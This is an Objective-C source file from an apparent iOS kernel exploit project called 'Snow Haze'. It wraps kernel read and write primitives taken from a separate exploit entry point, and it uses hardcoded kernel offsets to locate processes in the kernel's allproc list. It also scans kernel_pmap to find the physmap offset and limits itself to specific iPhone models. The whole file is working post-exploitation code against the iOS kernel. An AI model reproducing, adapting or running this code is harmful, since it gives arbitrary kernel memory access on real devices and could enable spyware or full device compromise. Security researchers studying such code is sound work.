/*
 * standalone_shim.m — kread/kwrite/phystokv without libjailbreak
 *
 * Uses the early KRW from silentIO.m (gPrimitives.kreadbuf/kwritebuf)
 * and hardcoded offsets from kernel_offsets_26_0.h.
 */

#import <Foundation/Foundation.h>
#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <unistd.h>
#include <sys/utsname.h>

#include "standalone_shim.h"
#include "../plugin/kernel_offsets_26_0.h"

/* Globals from silentIO.m */
typedef void (^kernel_map_accessor)(void *ptr);
struct kernel_primitives {
    int (*kreadbuf)(uint64_t kaddr, void *output, size_t size);
    int (*kwritebuf)(uint64_t kaddr, const void *input, size_t size);
    int (*physreadbuf)(uint64_t physaddr, void *output, size_t size);
    int (*physwritebuf)(uint64_t physaddr, const void *input, size_t size);
    unsigned krwMinSafeReadSize;
    uint64_t (*kcall)(uint64_t func, int argc, const uint64_t *argv);
    void (*kexec)(void *state);
    int (*kalloc_global)(uint64_t *addr, uint64_t size);
    int (*kalloc_local)(uint64_t *addr, uint64_t size);
    int (*kfree_global)(uint64_t addr, uint64_t size);
    int (*kmap)(uint64_t pa, uint64_t size, void **uaddr);
    int (*physaccess_mapped)(uint64_t pa, uint64_t size, kernel_map_accessor accessorBlock);
    uint64_t (*vtophys)(uint64_t ttep, uint64_t va);
    uint64_t (*phystokv)(uint64_t pa);
};

struct system_info {
    struct { uint64_t slide; uint64_t staticBase; } kernelConstant;
};

struct kernel_primitives gPrimitives = {0};
struct system_info gSystemInfo = {0};

uint64_t g_physmap_offset = 0;
uint64_t g_kernel_slide_ext = 0;
uint64_t g_kernel_ttep = 0;

/* silentIO.m entry point */
extern int exploit_init(const char *flavor);

/* ---- Logging ---- */

static snow_log_fn g_log_cb = NULL;

void snow_set_log_callback(snow_log_fn fn) { g_log_cb = fn; }

void snow_log(const char *fmt, ...) {
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (g_log_cb) g_log_cb(buf);
    NSLog(@"%s", buf);
}

/* ---- Primitives ---- */

uint64_t shim_kread64(uint64_t kva) {
    if (!gPrimitives.kreadbuf) return 0;
    if (kva < 0xfffffff000000000ULL && kva != 0) return 0;
    uint64_t val = 0;
    gPrimitives.kreadbuf(kva, &val, 8);
    return val;
}

void shim_kwrite64(uint64_t kva, uint64_t val) {
    if (!gPrimitives.kwritebuf) return;
    uint8_t tmp[32];
    gPrimitives.kreadbuf(kva, tmp, 32);
    *(uint64_t *)tmp = val;
    gPrimitives.kwritebuf(kva, tmp, 32);
}

uint64_t shim_kread_ptr(uint64_t kva) {
    uint64_t val = shim_kread64(kva);
    if (!val) return 0;
    val |= 0xffffff8000000000ULL;
    return val;
}

uint64_t shim_phystokv(uint64_t pa) {
    if (!g_physmap_offset) return 0;
    return pa + g_physmap_offset;
}

uint64_t shim_proc_find(pid_t pid) {
    uint64_t allproc = shim_kread_ptr(KSYM_ALLPROC + g_kernel_slide_ext);
    if (!allproc) return 0;
    uint64_t proc = allproc;
    for (int i = 0; i < 2048 && proc; i++) {
        int32_t p_pid = (int32_t)(shim_kread64(proc + KOFF_PROC_PID) & 0xFFFFFFFF);
        if (p_pid == pid) return proc;
        uint64_t next = shim_kread64(proc + 0x8);
        if (!next || next < 0xfffffff000000000ULL) break;
        proc = next | 0xffffff8000000000ULL;
    }
    return 0;
}

/* ---- Discover physmap offset ---- */

static int discover_physmap(void) {
    uint64_t kpmap_ptr = shim_kread_ptr(KSYM_KERNEL_PMAP + g_kernel_slide_ext);
    if (!kpmap_ptr) {
        snow_log("[shim] FAIL: kernel_pmap read returned 0");
        return -1;
    }
    snow_log("[shim] kernel_pmap = %llx", (unsigned long long)kpmap_ptr);

    /* Scan pmap struct — iOS 26 SPTM reorganized the layout.
     * We look for a pair (tte KVA, ttep PA) where:
     *   - tte >= 0xfffffff000000000  (kernel VA)
     *   - ttep is a DRAM PA (0x100000000..0x800000000 range)
     *   - tte > ttep  (physmap offset is positive)
     *   - the pair is within 64 bytes of each other */
    #define PMAP_SCAN_SLOTS 32
    uint64_t vals[PMAP_SCAN_SLOTS];

    snow_log("[shim] pmap struct dump (first 0x100 bytes):");
    for (int i = 0; i < PMAP_SCAN_SLOTS; i++) {
        vals[i] = shim_kread64(kpmap_ptr + (uint64_t)i * 8);
        snow_log("[shim]   +0x%02x = %016llx", i * 8, (unsigned long long)vals[i]);
    }

    #define IS_KVA(x)  ((x) >= 0xfffffff000000000ULL)
    #define IS_DRAM(x) ((x) >= 0x100000000ULL && (x) < 0x800000000ULL)

    /* Search: tte at slot i, ttep at slot j (|i-j| <= 4) */
    for (int i = 0; i < PMAP_SCAN_SLOTS; i++) {
        if (!IS_KVA(vals[i])) continue;
        uint64_t tte = vals[i];
        int jmin = (i > 4) ? i - 4 : 0;
        int jmax = (i + 5 < PMAP_SCAN_SLOTS) ? i + 5 : PMAP_SCAN_SLOTS;
        for (int j = jmin; j < jmax; j++) {
            if (j == i) continue;
            if (!IS_DRAM(vals[j])) continue;
            uint64_t ttep = vals[j];
            if (tte <= ttep) continue;
            uint64_t offset = tte - ttep;
            /* Sanity: physmap offset should be 0xfffffff000000000 ± reasonable delta */
            if (offset < 0xffffffee00000000ULL) continue;

            snow_log("[shim] FOUND: tte=%llx (+0x%x) ttep=%llx (+0x%x)",
                     (unsigned long long)tte, i * 8,
                     (unsigned long long)ttep, j * 8);
            g_physmap_offset = offset;
            g_kernel_ttep = ttep;
            snow_log("[shim] physmap_offset = %llx", (unsigned long long)offset);

            /* Verify round-trip */
            uint64_t verify = shim_kread64(ttep + offset);
            snow_log("[shim] verify: kread64(phystokv(ttep)) = %llx",
                     (unsigned long long)verify);
            return 0;
        }
    }

    snow_log("[shim] FAIL: no tte/ttep pair found in pmap struct");
    return -1;
    #undef IS_KVA
    #undef IS_DRAM
    #undef PMAP_SCAN_SLOTS
}

/* ---- Device check ---- */

bool snow_check_device(char *out_info, int out_len) {
    struct utsname u = {0};
    uname(&u);
    snprintf(out_info, out_len, "%s / %s", u.machine, u.release);
    bool ok = (strstr(u.machine, "iPhone17,1") != NULL ||
               strstr(u.machine, "iPhone17,2") != NULL);
    snow_log("[check] machine=%s release=%s %s",
             u.machine, u.release, ok ? "OK" : "UNSUPPORTED");
    return ok;
}

/* ---- Exploit wrapper ---- */

static int g_exploit_done = 0;

int snow_run_exploit(void) {
    snow_log("========================================");
    snow_log("Snow Haze — Kernel Exploit");
    snow_log("========================================");

    if (g_exploit_done) {
        snow_log("[exploit] already ran — reboot required to retry");
        return -99;
    }

    int r = exploit_init("default");
    g_exploit_done = 1;
    if (r != 0) {
        snow_log("[exploit] FAILED: %d", r);
        return r;
    }

    g_kernel_slide_ext = gSystemInfo.kernelConstant.slide;
    snow_log("[exploit] kernel_slide = %llx", (unsigned long long)g_kernel_slide_ext);

    r = discover_physmap();
    if (r != 0) {
        snow_log("[exploit] physmap discovery failed: %d", r);
        return r;
    }

    snow_log("[exploit] kernel r/w + physmap ready");
    return 0;
}

/* ---- SPTM probe wrapper ---- */

int snow_run_sptm_probe(void) {
    extern int standalone_sptm_probe(void);
    return standalone_sptm_probe();
}
